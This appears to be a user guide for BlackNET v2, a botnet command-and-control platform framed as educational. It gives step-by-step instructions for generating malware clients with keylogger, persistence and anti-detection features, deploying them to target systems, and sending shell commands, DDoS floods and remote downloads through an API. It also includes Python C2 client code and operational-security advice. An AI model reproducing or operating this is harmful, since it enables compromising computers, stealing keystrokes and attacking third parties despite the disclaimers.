# BlackNET v2 User Guide

## 📋 Overview

Welcome to BlackNET v2, an advanced educational platform for learning about botnet operations, cybersecurity, and network security. This guide will walk you through using the platform safely and effectively for educational purposes.

## 🎯 Educational Objectives

BlackNET v2 is designed to help you understand:

- **Botnet Architecture**: How botnets are structured and operate
- **Command and Control**: C2 server operations and client management
- **Malware Development**: Safe, educational malware generation
- **Network Security**: Defense against botnet attacks
- **Ethical Hacking**: Responsible security testing
- **Digital Forensics**: Investigating botnet activities

## ⚠️ Important Safety Notice

**BlackNET v2 is for EDUCATIONAL PURPOSES ONLY**

- Never use this platform for illegal activities
- Only test on systems you own or have explicit permission to test
- Respect all applicable laws and regulations
- Use the platform responsibly and ethically

## 🚀 Getting Started

### Account Registration

1. **Navigate to Registration**
   - Visit `https://blacknet-v2.org/register`
   - Or use the API endpoint: `POST /v1/auth/register`

2. **Fill Registration Form**
   ```json
   {
     "username": "your_username",
     "email": "your.email@example.com",
     "password": "secure_password_123",
     "confirmPassword": "secure_password_123"
   }
   ```

3. **Email Verification**
   - Check your email for verification link
   - Click the link to activate your account

4. **Two-Factor Authentication (Recommended)**
   - Go to Account Settings
   - Enable 2FA using authenticator app
   - Scan QR code and enter verification code

### First Login

1. **Login Credentials**
   ```json
   {
     "username": "your_username",
     "password": "your_password",
     "mfaCode": "123456"  // If 2FA enabled
   }
   ```

2. **Dashboard Overview**
   - Active clients count
   - Recent commands
   - System status
   - Security alerts

## 🤖 Client Management

### Understanding Clients

Clients are computers that connect to your BlackNET instance. Each client provides:

- **System Information**: OS, architecture, hostname
- **Network Details**: IP address, geolocation
- **Status**: Online/offline status and last seen time
- **Command History**: Previously executed commands

### Adding Clients

#### Method 1: Generated Malware
1. **Generate Client**
   - Navigate to "Malware Generator"
   - Select platform (Windows/Linux/macOS)
   - Configure options
   - Download generated client

2. **Deploy Client**
   - Run the downloaded file on target system
   - Client will automatically connect to your server

#### Method 2: Manual Connection
```bash
# Python client example
import socket
import json

def connect_to_server():
    client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    client.connect(('your-server.com', 443))

    # Send client info
    client_info = {
        'client_id': 'unique_id',
        'hostname': socket.gethostname(),
        'ip': socket.gethostbyname(socket.gethostname()),
        'os': 'Linux'
    }

    client.send(json.dumps(client_info).encode())
    client.close()

connect_to_server()
```

### Managing Clients

#### View Client Details
```http
GET /v1/clients/{id}
Authorization: Bearer <token>
```

**Response:**
```json
{
  "success": true,
  "data": {
    "client": {
      "id": "uuid",
      "clientId": "unique_id",
      "ipAddress": "192.168.1.100",
      "hostname": "victim-pc",
      "operatingSystem": "Windows 10",
      "status": "online",
      "lastSeen": "2024-01-15T10:30:00Z",
      "commands": [
        {
          "id": "uuid",
          "type": "shell",
          "status": "completed",
          "result": "command output"
        }
      ]
    }
  }
}
```

#### Filter Clients
- **By Status**: Online, offline, suspended
- **By Country**: Geographic filtering
- **By OS**: Windows, Linux, macOS
- **By Activity**: Recently active clients

## ⚡ Command Execution

### Command Types

#### 1. Shell Commands
Execute system commands on clients:
```json
{
  "clientIds": ["client-uuid-1", "client-uuid-2"],
  "command": {
    "type": "shell",
    "parameters": {
      "command": "whoami && pwd && ls -la"
    }
  }
}
```

**Common Shell Commands:**
```bash
# System information
whoami
hostname
uname -a
cat /etc/os-release

# Network information
ip addr show
netstat -tuln
arp -a

# Process information
ps aux
top -n 1
systemctl list-units --type=service

# File system
df -h
ls -la /home/user/
find / -name "*.conf" 2>/dev/null
```

#### 2. DDoS Commands
Simulate distributed denial of service attacks:
```json
{
  "clientIds": ["client-uuid-1"],
  "command": {
    "type": "ddos",
    "parameters": {
      "target": "example.com",
      "method": "http_flood",
      "duration": 60,
      "threads": 10
    }
  }
}
```

**DDoS Methods:**
- **HTTP Flood**: Overwhelm with HTTP requests
- **TCP SYN Flood**: Exhaust server resources
- **UDP Flood**: Send massive UDP packets
- **Slowloris**: Keep connections open

#### 3. Download Commands
Download files to clients:
```json
{
  "clientIds": ["client-uuid-1"],
  "command": {
    "type": "download",
    "parameters": {
      "url": "https://example.com/file.txt",
      "destination": "/tmp/downloaded_file.txt"
    }
  }
}
```

#### 4. Message Commands
Display messages on clients:
```json
{
  "clientIds": ["client-uuid-1"],
  "command": {
    "type": "message",
    "parameters": {
      "message": "System maintenance required",
      "title": "Important Notice"
    }
  }
}
```

#### 5. Webpage Commands
Open URLs in clients' browsers:
```json
{
  "clientIds": ["client-uuid-1"],
  "command": {
    "type": "webpage",
    "parameters": {
      "url": "https://blacknet-v2.org/educational-content"
    }
  }
}
```

### Executing Commands

#### Via Web Interface
1. **Select Clients**
   - Choose target clients from the list
   - Use filters to narrow selection

2. **Choose Command Type**
   - Select from available command types
   - Fill in required parameters

3. **Execute**
   - Review command details
   - Click "Execute" to send commands

#### Via API
```python
import requests

def execute_command(token, client_ids, command_type, parameters):
    url = "https://api.blacknet-v2.org/v1/commands"
    headers = {"Authorization": f"Bearer {token}"}
    data = {
        "clientIds": client_ids,
        "command": {
            "type": command_type,
            "parameters": parameters
        }
    }

    response = requests.post(url, json=data, headers=headers)
    return response.json()

# Example: Execute shell command
result = execute_command(
    token="your_jwt_token",
    client_ids=["client-uuid-1"],
    command_type="shell",
    parameters={"command": "echo 'Hello from BlackNET'"}
)
```

### Monitoring Command Execution

#### Real-time Updates
- Commands update in real-time via WebSocket
- Status changes: queued → executing → completed/failed
- View execution results and errors

#### Command History
```http
GET /v1/commands?clientId=client-uuid&page=1&limit=50
Authorization: Bearer <token>
```

## 🦠 Malware Generator

### Educational Purpose

The malware generator is designed for:

- **Learning Malware Techniques**: Understand how malware works
- **Reverse Engineering**: Analyze generated samples
- **Security Research**: Study detection and prevention
- **Educational Demonstrations**: Show concepts safely

### Generating Malware

#### Step 1: Select Template
```http
GET /v1/generator/templates
Authorization: Bearer <token>
```

**Available Templates:**
- **Basic Python Bot**: Simple connection and command execution
- **Advanced Python Bot**: Persistence, anti-detection features
- **Windows Executable**: Compiled malware with obfuscation
- **Cross-platform**: Works on multiple operating systems

#### Step 2: Configure Malware
```json
{
  "type": "python",
  "platform": "linux",
  "configuration": {
    "serverUrl": "https://your-server.com",
    "clientId": "unique-client-id",
    "features": [
      "ddos",
      "keylogger",
      "persistence",
      "anti-detection"
    ],
    "antiDetection": {
      "obfuscation": true,
      "polymorphism": true,
      "encryption": true
    }
  }
}
```

#### Step 3: Generate and Download
```http
POST /v1/generator/malware
Authorization: Bearer <token>
Content-Type: application/json

{
  "type": "python",
  "platform": "linux",
  "configuration": {
    "serverUrl": "https://your-server.com",
    "clientId": "unique-client-id",
    "features": ["ddos", "keylogger"]
  }
}
```

**Response:**
```json
{
  "success": true,
  "data": {
    "downloadUrl": "https://api.blacknet-v2.org/v1/downloads/malware/abc123",
    "expiresAt": "2024-01-15T12:00:00Z",
    "fileSize": 245760,
    "checksum": "sha256_hash"
  }
}
```

### Analyzing Generated Malware

#### Safe Analysis Techniques
```bash
# Create isolated analysis environment
docker run -it --rm -v /path/to/malware:/malware ubuntu:latest

# Basic static analysis
file malware_sample.py
strings malware_sample.py
python -m py_compile malware_sample.py

# Dynamic analysis (in sandbox)
# Use tools like Cuckoo Sandbox, Joe Sandbox
```

#### Understanding the Code
```python
# Example generated malware structure
import socket
import json
import base64
import subprocess
from cryptography.fernet import Fernet

class BlackNETClient:
    def __init__(self):
        self.server_url = "https://your-server.com"
        self.client_id = "unique-client-id"
        self.encryption_key = b'your_encryption_key'

    def connect(self):
        """Establish connection to C2 server"""
        # Implementation details...

    def execute_command(self, command):
        """Execute received commands"""
        # Implementation details...

    def heartbeat(self):
        """Send periodic heartbeat"""
        # Implementation details...

if __name__ == "__main__":
    client = BlackNETClient()
    client.run()
```

## 📊 Analytics and Monitoring

### Dashboard Metrics

#### Real-time Statistics
- **Active Clients**: Currently online clients
- **Command Success Rate**: Percentage of successful commands
- **Geographic Distribution**: Client locations on map
- **System Performance**: CPU, memory, disk usage

#### Historical Analytics
```http
GET /v1/analytics/dashboard
Authorization: Bearer <token>
```

**Response:**
```json
{
  "success": true,
  "data": {
    "totalClients": 150,
    "onlineClients": 89,
    "offlineClients": 61,
    "commandsExecuted": 1250,
    "activeCountries": 25,
    "systemHealth": {
      "cpu": 45.2,
      "memory": 67.8,
      "disk": 23.1
    }
  }
}
```

### Geographic Analysis
```http
GET /v1/analytics/geography
Authorization: Bearer <token>
```

**Response:**
```json
{
  "success": true,
  "data": {
    "countries": [
      {
        "country": "US",
        "count": 45,
        "percentage": 30.0
      },
      {
        "country": "DE",
        "count": 32,
        "percentage": 21.3
      }
    ]
  }
}
```

## 🔒 Security Best Practices

### Account Security
- **Use Strong Passwords**: Minimum 12 characters, mixed case, numbers, symbols
- **Enable 2FA**: Always use two-factor authentication
- **Regular Password Changes**: Update passwords every 90 days
- **Monitor Login Activity**: Check recent login locations

### Operational Security
- **Use VPN**: Always connect through VPN
- **HTTPS Only**: Never use HTTP
- **Regular Backups**: Backup your data regularly
- **Monitor Logs**: Review security logs regularly

### Client Security
- **Test on Owned Systems**: Only use on systems you control
- **Legal Compliance**: Ensure all activities are legal
- **Ethical Guidelines**: Follow responsible disclosure practices
- **Clean Up**: Remove clients after testing

## 🛠️ Troubleshooting

### Common Issues

#### Client Connection Problems
```bash
# Check network connectivity
ping your-server.com

# Verify port accessibility
telnet your-server.com 443

# Check firewall settings
sudo ufw status
sudo iptables -L
```

#### Command Execution Failures
```python
# Check command syntax
def validate_command(command):
    if not command.strip():
        return False
    if len(command) > 1000:
        return False
    return True

# Verify client status
def check_client_status(client_id):
    response = requests.get(f"/v1/clients/{client_id}")
    return response.json()["data"]["client"]["status"]
```

#### API Authentication Issues
```python
# Refresh token if expired
def refresh_token(refresh_token):
    response = requests.post("/v1/auth/refresh", json={
        "refreshToken": refresh_token
    })
    return response.json()["token"]

# Check token validity
def validate_token(token):
    try:
        # Decode JWT and check expiration
        decoded = jwt.decode(token, SECRET_KEY, algorithms=["HS256"])
        return decoded["exp"] > time.time()
    except:
        return False
```

### Getting Help

#### Support Channels
- **Documentation**: Check this user guide first
- **API Documentation**: Visit `/docs` endpoint
- **Community Forum**: Join discussions at community.blacknet-v2.org
- **Email Support**: support@blacknet-v2.org

#### Debug Information
```bash
# System information
uname -a
python --version
docker --version

# Network diagnostics
traceroute your-server.com
nslookup your-server.com

# Log files
tail -f /var/log/blacknet/api.log
tail -f /var/log/blacknet/client.log
```

## 📚 Educational Resources

### Learning Paths

#### Beginner Level
1. **Setup and Configuration**
   - Account creation and 2FA setup
   - Understanding the dashboard
   - Basic client management

2. **First Commands**
   - Simple shell commands
   - System information gathering
   - File operations

3. **Malware Analysis**
   - Understanding generated code
   - Static analysis techniques
   - Safe execution in sandbox

#### Intermediate Level
1. **Advanced Commands**
   - DDoS simulation
   - Network reconnaissance
   - Persistence mechanisms

2. **Botnet Architecture**
   - C2 communication patterns
   - Client distribution strategies
   - Command queuing systems

3. **Security Evasion**
   - Anti-detection techniques
   - Code obfuscation
   - Polymorphic malware

#### Advanced Level
1. **Custom Malware Development**
   - Writing custom modules
   - Advanced persistence
   - Rootkit development

2. **Network Security**
   - Intrusion detection
   - Traffic analysis
   - Defense mechanisms

3. **Digital Forensics**
   - Log analysis
   - Artifact collection
   - Incident response

### Recommended Tools

#### Analysis Tools
- **Wireshark**: Network traffic analysis
- **IDA Pro**: Reverse engineering
- **OllyDbg**: Dynamic analysis
- **Process Monitor**: System activity monitoring

#### Security Tools
- **Nmap**: Network scanning
- **Metasploit**: Penetration testing
- **Snort**: Intrusion detection
- **OSSEC**: Host-based intrusion detection

### Code Examples

#### Python Client Development
```python
import socket
import ssl
import json
import time
from cryptography.fernet import Fernet

class EducationalClient:
    def __init__(self, server_host, server_port, client_id):
        self.server_host = server_host
        self.server_port = server_port
        self.client_id = client_id
        self.context = ssl.create_default_context()
        self.cipher = Fernet(b'your-encryption-key')

    def connect(self):
        """Secure connection to C2 server"""
        with socket.create_connection((self.server_host, self.server_port)) as sock:
            with self.context.wrap_socket(sock, server_hostname=self.server_host) as ssock:
                # Send encrypted client info
                client_info = {
                    'client_id': self.client_id,
                    'timestamp': int(time.time())
                }
                encrypted_data = self.cipher.encrypt(json.dumps(client_info).encode())
                ssock.send(encrypted_data)

                # Receive commands
                while True:
                    try:
                        data = ssock.recv(4096)
                        if not data:
                            break
                        decrypted_data = self.cipher.decrypt(data)
                        command = json.loads(decrypted_data.decode())
                        self.execute_command(command)
                    except:
                        break

    def execute_command(self, command):
        """Execute received commands safely"""
        if command['type'] == 'shell':
            # Only allow safe commands
            safe_commands = ['whoami', 'hostname', 'date']
            if command['parameters']['command'] in safe_commands:
                result = subprocess.run(
                    command['parameters']['command'],
                    shell=True,
                    capture_output=True,
                    text=True,
                    timeout=30
                )
                return result.stdout
        return "Command not allowed"

# Usage
client = EducationalClient('your-server.com', 443, 'client-123')
client.connect()
```

## 🤝 Contributing

### Educational Contributions
- **Bug Reports**: Report security issues responsibly
- **Feature Requests**: Suggest educational improvements
- **Documentation**: Help improve learning materials
- **Code Reviews**: Review security implementations

### Responsible Disclosure
If you find security vulnerabilities:
1. **Do not exploit** the vulnerability
2. **Report privately** to security@blacknet-v2.org
3. **Provide details** for reproduction
4. **Allow time** for fixes before public disclosure

## 📄 Legal and Compliance

### Terms of Service
- **Educational Use Only**: Platform for learning cybersecurity
- **No Illegal Activities**: Prohibited by law
- **Data Privacy**: Your data is protected and not shared
- **Accountability**: You are responsible for your actions

### Compliance
- **GDPR**: European data protection compliance
- **CCPA**: California privacy rights
- **Educational Exemptions**: Legal protections for educational use
- **Ethical Guidelines**: Following cybersecurity best practices

---

**Remember**: Knowledge is power, but with great power comes great responsibility. Use BlackNET v2 wisely and ethically to advance your cybersecurity knowledge and skills.